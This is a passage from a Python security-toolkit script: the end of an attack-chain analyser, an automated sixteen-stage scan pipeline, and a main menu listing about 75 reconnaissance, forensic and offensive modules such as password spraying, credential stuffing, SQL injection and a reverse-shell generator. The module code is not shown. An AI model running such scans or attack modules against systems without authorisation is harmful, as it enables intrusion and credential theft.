                    "3. Intercepted traffic → credential theft",
                    "4. Impact: Session hijacking, data exfiltration"
                ],
                "mitigation": "Enforce TLS 1.3, disable weak ciphers, enable HSTS"
            })

    # Chain 3: Info Leak → Targeted Attack
    if recon_issues and open_ports:
        chains.append({
            "name": "INFO LEAK → TARGETED ATTACK",
            "level": "HIGH",
            "color": C.Y,
            "steps": [
                "1. DNS/Subdomain enumeration reveals infrastructure",
                "2. Exposed services mapped with version info",
                "3. Attacker crafts targeted exploits for specific versions",
                "4. Impact: Precision attacks on known vulnerable services"
            ],
            "mitigation": "Minimize DNS exposure, hide service versions, reduce attack surface"
        })

    # Chain 4: Default Creds → Lateral Movement
    db_ports = [p for p in open_ports if any(s in p.get("value","").lower() for s in ["mysql","postgres","mongo","redis"])]
    if db_ports:
        chains.append({
            "name": "DEFAULT CREDS → DATA BREACH → LATERAL MOVEMENT",
            "level": "CRITICAL",
            "color": C.R,
            "steps": [
                "1. Database ports exposed to network",
                "2. Default/weak credentials likely present",
                "3. Data exfiltration → pivot to internal network",
                "4. Impact: Full data breach + lateral movement"
            ],
            "mitigation": "Restrict DB access by IP, enforce strong auth, enable encryption"
        })

    # Chain 5: SMB/RDP → Remote Code Execution
    smb_rdp = [p for p in open_ports if any(s in p.get("value","").lower() for s in ["smb","rdp","netbios"])]
    if smb_rdp:
        chains.append({
            "name": "SMB/RDP → REMOTE CODE EXECUTION",
            "level": "CRITICAL",
            "color": C.R,
            "steps": [
                "1. SMB/RDP ports exposed (445/3389)",
                "2. EternalBlue/BlueKeep exploit possible",
                "3. Remote code execution → full system takeover",
                "4. Impact: Wormable propagation, ransomware deployment"
            ],
            "mitigation": "Disable SMBv1, patch immediately, restrict RDP access"
        })

    # Display chains
    if chains:
        out(f"  {'═'*58}", C.R)
        out(f"  {len(chains)} ATTACK CHAINS DETECTED", C.R + C.BOLD)
        out(f"  {'═'*58}", C.R)

        for i, chain in enumerate(chains):
            out(f"\n  {chain['color']}{C.BOLD}CHAIN {i+1}: {chain['name']}{C.RESET}")
            out(f"  Severity: {chain['level']}", chain['color'])
            out(f"  {'─'*55}", C.DIM)
            for step in chain["steps"]:
                out(f"    {step}", C.W, indent=4)
            out(f"  {'─'*55}", C.DIM)
            out(f"  Mitigation: {chain['mitigation']}", C.G, indent=4)
            Report.add("Chain Analysis", f"chain_{i+1}", chain["name"], "critical" if "CRITICAL" in chain["level"] else "high")
    else:
        out(f"  No significant attack chains detected.", C.G)
        out(f"  Target has limited exploitable paths.", C.G)

    # Kill chain visualization
    out(f"\n  {'═'*58}", C.R)
    out(f"  KILL CHAIN MODEL:", C.R + C.BOLD)
    out(f"  Recon → Weaponize → Deliver → Exploit → Install → C2 → Actions", C.Y)
    out(f"  {'─'*55}", C.DIM)

    # Map findings to kill chain phases
    phases = {
        "Reconnaissance": bool(recon_issues),
        "Weaponization": bool(web_issues),
        "Delivery": bool(open_ports),
        "Exploitation": bool(web_issues or ssl_issues),
        "Installation": bool(db_ports or smb_rdp),
        "Command & Control": False,
        "Actions on Objectives": False
    }
    for phase, active in phases.items():
        status = f"{C.R}ACTIVE" if active else f"{C.G}inactive"
        out(f"    [{status}{C.RESET}] {phase}", C.W, indent=4)

    Report.score("Chain Analysis", max(0, 100 - len(chains) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# AUTO FULL SCAN — Pipeline
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def auto_full_scan(target):
    """Comprehensive automated security assessment pipeline"""
    header("AUTO FULL SCAN — Professional Pipeline")
    out(f"Target: {target}", C.CY + C.BOLD)
    out(f"Time  : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", C.W)
    out(f"Mode  : Full Automated Assessment (16 stages)\n", C.W)

    # Auto-input: modules that call input() get target automatically
    import builtins
    _original_input = builtins.input
    call_count = [0]
    def auto_input(prompt=""):
        call_count[0] += 1
        # Print the prompt so user sees what was asked
        if prompt:
            print(f"{C.DIM}  [auto] {prompt}{C.RESET}")
        return target
    builtins.input = auto_input

    # Define scan pipeline
    stages = [
        ("IP Intelligence",       lambda: mod_ip_intel(target)),
        ("Port Scanner",          lambda: mod_port_scanner(target)),
        ("SSL/TLS Analysis",      lambda: mod_ssl_analysis(target)),
        ("Subdomain Enum",        lambda: mod_subdomain_enum()),
        ("DNS Enumeration",       lambda: mod_dns_enum()),
        ("Web Crawler",           lambda: mod_web_crawler()),
        ("CVE Mapper",            lambda: mod_cve_mapper(target)),
        ("WAF Detection",         lambda: mod_waf_detect()),
        ("Directory Bruteforce",  lambda: mod_dir_bruteforcer()),
        ("Threat Intelligence",   lambda: mod_threat_intel(target)),
        ("DNS Zone Transfer",     lambda: mod_dns_zone_transfer()),
        ("Service Detection",     lambda: mod_service_detect()),
        ("HTTP Security Test",    lambda: mod_http_security()),
        ("Kernel Vuln Check",     lambda: mod_kernel_vuln()),
        ("APT Hunter",            lambda: mod_apt_hunter()),
        ("Chain Attack Analysis", lambda: chain_attack_detector(target)),
    ]

    t0 = time.time()
    open_ports = []
    results_summary = []

    for i, (name, func) in enumerate(stages):
        print_progress(i, len(stages), f"Running: {name}")
        out(f"\n\n  {'─'*58}", C.B)
        out(f"  Stage {i+1}/{len(stages)}: {name}", C.CY + C.BOLD)
        out(f"  {'─'*58}", C.B)

        stage_start = time.time()
        try:
            result = func()
            stage_time = time.time() - stage_start

            # Capture port scan results for later stages
            if name == "Port Scanner" and result:
                open_ports = result

            # Get findings count for this stage
            stage_findings = len([f for f in Report.data["findings"]
                                if f.get("module", "").lower().startswith(name.lower().split()[0])])

            status_color = C.G if stage_findings == 0 else C.Y if stage_findings < 3 else C.R
            results_summary.append((name, stage_time, stage_findings, status_color))

            out(f"\n  [{name}] Completed in {stage_time:.1f}s — {stage_findings} finding(s)", status_color)

        except Exception as e:
            stage_time = time.time() - stage_start
            results_summary.append((name, stage_time, 0, C.Y))
            out(f"\n  [{name}] Skipped: {str(e)[:60]}", C.Y)

    print_progress(len(stages), len(stages), "Complete!")

    # Final Summary
    elapsed = time.time() - t0
    total_findings = len(Report.data["findings"])
    total_scores = len(Report.data["scores"])

    # Severity breakdown
    sev_counts = {}
    for f in Report.data["findings"]:
        s = f.get("severity", "info")
        sev_counts[s] = sev_counts.get(s, 0) + 1

    # Risk score
    risk = sev_counts.get("critical",0)*10 + sev_counts.get("high",0)*5 + sev_counts.get("medium",0)*2 + sev_counts.get("low",0)*1
    if risk >= 50: grade, gc = "CRITICAL", C.R + C.BOLD
    elif risk >= 30: grade, gc = "HIGH", C.R
    elif risk >= 15: grade, gc = "MEDIUM", C.Y
    elif risk >= 5: grade, gc = "LOW", C.G
    else: grade, gc = "SECURE", C.G + C.BOLD

    out(f"\n{'━'*62}", C.B)
    out(f"  FULL SCAN COMPLETE", C.CY + C.BOLD)
    out(f"{'━'*62}", C.B)
    out(f"  Duration : {elapsed:.1f}s", C.W)
    out(f"  Modules  : {len(stages)} executed", C.W)
    out(f"  Findings : {total_findings}", C.W)
    out(f"  Scores   : {total_scores} modules rated", C.W)

    out(f"\n  RISK ASSESSMENT:", C.BOLD + C.CY)
    out(f"  Overall Grade: {gc}{grade}{C.RESET}", C.BOLD, indent=4)
    out(f"  Risk Score : {risk} points", C.W, indent=4)
    if sev_counts:
        out(f"  Breakdown  : ", C.W, indent=4, end="")
        parts = []
        for sev in ["critical", "high", "medium", "low", "info"]:
            if sev in sev_counts:
                sc = {"critical": C.R, "high": C.R, "medium": C.Y, "low": C.G, "info": C.CY}.get(sev, C.W)
                parts.append(f"{sc}{sev.upper()}: {sev_counts[sev]}{C.RESET}")
        print("  ".join(parts))

    # Stage summary table
    out(f"\n  STAGE RESULTS:", C.BOLD + C.CY)
    out(f"  {'Stage':<25} {'Time':>8} {'Findings':>10} {'Status':>10}", C.W + C.BOLD)
    out(f"  {'─'*55}", C.B)
    for name, stime, sfind, scolor in results_summary:
        status = "CLEAN" if sfind == 0 else f"{sfind} issue(s)"
        out(f"  {name:<25} {stime:>6.1f}s {sfind:>10} {scolor}{status:>10}{C.RESET}", C.W)

    # Export
    out(f"\n  Exporting reports...", C.Y)
    jpath, cpath, hpath = Report.export_all(target)
    out(f"  [✓] JSON : {jpath}", C.G, indent=4)
    out(f"  [✓] CSV  : {cpath}", C.G, indent=4)
    out(f"  [✓] HTML : {hpath}", C.G, indent=4)

    # Save session
    spath = save_session(target, f"Full scan — {total_findings} findings, grade: {grade}")
    out(f"  [✓] Session: {spath}", C.G, indent=4)

    # Restore normal input for user interaction
    builtins.input = _original_input

    out(f"\n  Open HTML report? (y/n): ", C.Y, end="")
    try:
        import webbrowser
        ans = input().strip().lower()
        if ans == 'y':
            webbrowser.open(f"file:///{os.path.abspath(hpath)}")
            out(f"  Opened in browser!", C.G, indent=4)
    except:
        input()

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MAIN MENU
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def main():
    if sys.platform == 'win32':
        os.system('color')

    # Dramatic startup splash
    splash_screen()
    input(f"\n  {C.R}{C.BOLD}Press ENTER to access framework...{C.RESET}")

    while True:
        os.system('cls' if sys.platform == 'win32' else 'clear')
        banner()

        print(f"\n{C.R}  ┌{'─'*54}┐{C.RESET}")
        print(f"{C.R}  │{C.R}{C.BOLD}  ⚡ RECONNAISSANCE{C.RESET}                              {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [01] IP Intelligence     [02] Port Scanner       {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [03] SSL/TLS Analysis    [04] Subdomain Enum     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [05] DNS Enumeration     [06] Web Crawler        {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [27] DNS Zone Transfer  [28] Service Version    {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [36] Subdomain Takeover [39] TCP Fingerprint    {C.R}│{C.RESET}")
        print(f"{C.R}  ├{'─'*54}┤{C.RESET}")
        print(f"{C.R}  │{C.R}{C.BOLD}  ☠  OFFENSIVE{C.RESET}                                      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [07] Hash Cracker        [08] Dir Bruteforcer    {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [09] CVE Mapper          [10] WAF Detection      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [26] HTTP Security Test  [38] CORS Tester        {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [37] JS Recon            [40] Redirect/SSRF      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [41] VHost Brute Force   [46] SQL Injection      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [47] XSS Automation      [48] XXE/SSRF Chain     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [51] Cmd Injection       [52] Deserialization    {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [53] File Upload Test                            {C.R}│{C.RESET}")
        print(f"{C.R}  ├{'─'*54}┤{C.RESET}")
        print(f"{C.R}  │{C.G}{C.BOLD}  🔐 CRYPTOGRAPHY{C.RESET}                                    {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [11] Crypto Tools        [12] Password Audit     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [13] Password Generator  [42] JWT Vuln Tester    {C.R}│{C.RESET}")
        print(f"{C.R}  ├{'─'*54}┤{C.RESET}")
        print(f"{C.R}  │{C.M}{C.BOLD}  🔍 FORENSICS{C.RESET}                                       {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [17] File Forensics      [18] Binary/EXE Analysis{C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [19] Process Forensics   [20] Persistence Analysis{C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [25] Email Forensics     [35] Log Forensics      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [44] Web Shell Detector  [49] Privesc Checker    {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [55] Container Escape                            {C.R}│{C.RESET}")
        print(f"{C.R}  ├{'─'*54}┤{C.RESET}")
        print(f"{C.R}  │{C.Y}{C.BOLD}  🌐 NETWORK & OSINT{C.RESET}                                 {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [14] OSINT Username      [15] LAN Scanner        {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [16] Threat Intel        [21] Packet Sniffer     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [22] ARP Spoof Detect    [23] SNMP Enumeration   {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [29] Net Vuln Scanner    [30] WiFi Audit         {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [34] Reverse DNS Sweep   [43] AD Enumeration     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [50] Lateral Movement    [54] Cloud Storage      {C.R}│{C.RESET}")
        print(f"{C.R}  ├{'─'*54}┤{C.RESET}")
        print(f"{C.R}  │{C.R}{C.BOLD}  💀 ADVANCED ATTACK{C.RESET}                                 {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [24] Password Spray      [31] Credential Stuff   {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [32] HTTP Smuggling      [33] API Fuzzer         {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [45] Exploit Suggester   [56] LDAP Injection     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [57] SSTI Tester         [58] Race Condition     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [59] WebSocket Security  [60] GraphQL Injection  {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [61] Prototype Pollution [62] Cache Poisoning    {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [63] OAuth Testing       [64] Supply Chain Audit {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [65] Header Injection                              {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [66] Binary Exploit      [67] Kernel Vuln Scanner{C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [68] Reverse Shell Gen   [69] Zero-Day Fuzzer    {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [70] C2 Framework Detect                             {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [71] Memory Fuzzer       [72] AD Attack Path     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [73] Firmware Analysis   [74] MITM Detection     {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [75] APT Hunter                                        {C.R}│{C.RESET}")
        print(f"{C.R}  ├{'─'*54}┤{C.RESET}")
        print(f"{C.R}  │{C.CY}{C.BOLD}  ⚙  AUTOMATION{C.RESET}                                      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.M}  [99] Auto Full Scan (all modules + HTML report)  {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [94] Attack Chain Analyzer (kill chain detection){C.R}│{C.RESET}")
        print(f"{C.R}  ├{'─'*54}┤{C.RESET}")
        print(f"{C.R}  │{C.CY}{C.BOLD}  💾 SESSION MANAGEMENT{C.RESET}                               {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [96] Save Session         [97] Load Session      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.W}  [98] Export Report        [95] Clear Report      {C.R}│{C.RESET}")
        print(f"{C.R}  │{C.R}  [00] Exit                                        {C.R}│{C.RESET}")
        print(f"{C.R}  └{'─'*54}┘{C.RESET}")

        choice = input(f"\n  {C.R}root@cyber-toolkit{C.W}:~# {C.RESET}").strip()

        if choice == '00':
            out("\n  Shutting down framework. Stay in the shadows.\n", C.R + C.BOLD)
            break
        elif choice == '01':
            t = input("  Target IP/Domain: ").strip()
            if t: mod_ip_intel(t)
        elif choice == '02':
            t = input("  Target IP/Domain: ").strip()
            if t: mod_port_scanner(t)
        elif choice == '03':
            t = input("  Domain (e.g. google.com): ").strip()
            if t: mod_ssl_analysis(t)
        elif choice == '04':
            mod_subdomain_enum()
        elif choice == '05':
            mod_dns_enum()
        elif choice == '06':
            mod_web_crawler()
        elif choice == '07':
            mod_hash_cracker()
        elif choice == '08':
            mod_dir_bruteforcer()
        elif choice == '09':
            t = input("  Target IP/Domain: ").strip()
            if t: mod_cve_mapper(t)
        elif choice == '10':
            mod_waf_detect()
        elif choice == '11':
            mod_crypto()
        elif choice == '12':
            mod_password_audit()
        elif choice == '13':
            mod_password_generator()
        elif choice == '14':
            mod_osint()
        elif choice == '15':
            mod_lan_scanner()
        elif choice == '16':
            t = input("  Target IP/Domain: ").strip()
            if t: mod_threat_intel(t)
        elif choice == '17':
            mod_file_forensics()
        elif choice == '18':
            mod_binary_analysis()
        elif choice == '19':
            mod_process_forensics()
        elif choice == '20':
            mod_persistence()
        elif choice == '21':
            mod_packet_sniffer()
        elif choice == '22':
            mod_arp_detect()
        elif choice == '23':
            mod_snmp_enum()
        elif choice == '24':
            mod_password_spray()
        elif choice == '25':
            mod_email_forensics()
        elif choice == '26':
            mod_http_security()
        elif choice == '27':
            mod_dns_zone_transfer()
        elif choice == '28':
            mod_service_detect()
        elif choice == '29':
            mod_net_vuln_scan()
        elif choice == '30':
            mod_wifi_audit()
        elif choice == '31':
            mod_credential_stuff()
        elif choice == '32':
            mod_http_smuggling()
        elif choice == '33':
            mod_api_fuzzer()
        elif choice == '34':
            mod_reverse_dns()
        elif choice == '35':
            mod_log_forensics()
        elif choice == '36':
            mod_subdomain_takeover()
        elif choice == '37':
            mod_js_recon()
        elif choice == '38':
            mod_cors_tester()
        elif choice == '39':
            mod_tcp_fingerprint()
        elif choice == '40':
            mod_redirect_ssrf()
        elif choice == '41':
            mod_vhost_brute()
        elif choice == '42':
            mod_jwt_vuln()
        elif choice == '43':
            mod_ad_enum()
        elif choice == '44':
            mod_webshell_detect()
        elif choice == '45':
            mod_exploit_suggest()
        elif choice == '46':
            mod_sqli_auto()
        elif choice == '47':
            mod_xss_auto()
        elif choice == '48':
            mod_xxe_ssrf_chain()
        elif choice == '49':
            mod_privesc_check()
        elif choice == '50':
            mod_lateral_movement()
        elif choice == '51':
            mod_cmd_injection()
        elif choice == '52':
            mod_deserialization()
        elif choice == '53':
            mod_file_upload()
        elif choice == '54':
            mod_cloud_storage()
        elif choice == '55':
            mod_container_escape()
        elif choice == '56':
            mod_ldap_injection()
        elif choice == '57':
            mod_ssti()
        elif choice == '58':
            mod_race_condition()
        elif choice == '59':
            mod_websocket_security()
        elif choice == '60':
            mod_graphql()
        elif choice == '61':
            mod_prototype_pollution()
        elif choice == '62':
            mod_cache_poisoning()
        elif choice == '63':
            mod_oauth_security()
        elif choice == '64':
            mod_supply_chain()
        elif choice == '65':
            mod_header_injection()
        elif choice == '66':
            mod_binary_exploit()
        elif choice == '67':
            mod_kernel_vuln()
        elif choice == '68':
            mod_reverse_shell()
        elif choice == '69':
            mod_zero_day_fuzz()
        elif choice == '70':
            mod_c2_detect()
        elif choice == '71':
            mod_memory_fuzz()
        elif choice == '72':
            mod_ad_attack_path()
        elif choice == '73':
            mod_firmware_analysis()
        elif choice == '74':
            mod_mitm_detect()
        elif choice == '75':
            mod_apt_hunter()
        elif choice == '99':
            t = input("  Target IP/Domain for full scan: ").strip()
            if t: auto_full_scan(t)
        elif choice == '94':
            t = input("  Target IP/Domain: ").strip()
            if t: chain_attack_detector(t)
        elif choice == '96':
            header("SAVE SESSION")
            t = input("  Target name (or current): ").strip() or "session"
            notes = input("  Notes (optional): ").strip()
            spath = save_session(t, notes)
            out(f"  [✓] Session saved: {spath}", C.G)
        elif choice == '97':
            header("LOAD SESSION")
            load_session()
        elif choice == '98':
            header("EXPORT REPORT")
            t = input("  Target name for report: ").strip() or "export"
            out(f"  Generating reports...", C.Y)
            jpath, cpath, hpath = Report.export_all(t)
            out(f"  [✓] JSON : {jpath}", C.G, indent=4)
            out(f"  [✓] CSV  : {cpath}", C.G, indent=4)
            out(f"  [✓] HTML : {hpath}", C.G, indent=4)
        elif choice == '95':
            header("CLEAR REPORT")
            count = len(Report.data["findings"])
            Report.data["findings"] = []
            Report.data["scores"] = {}
            out(f"  [✓] Report cleared ({count} findings removed)", C.G)
        else:
            out("  [!] Invalid choice", C.R)

        input(f"\n  {C.DIM}Press Enter to continue...{C.RESET}")

if __name__ == "__main__":
    main()
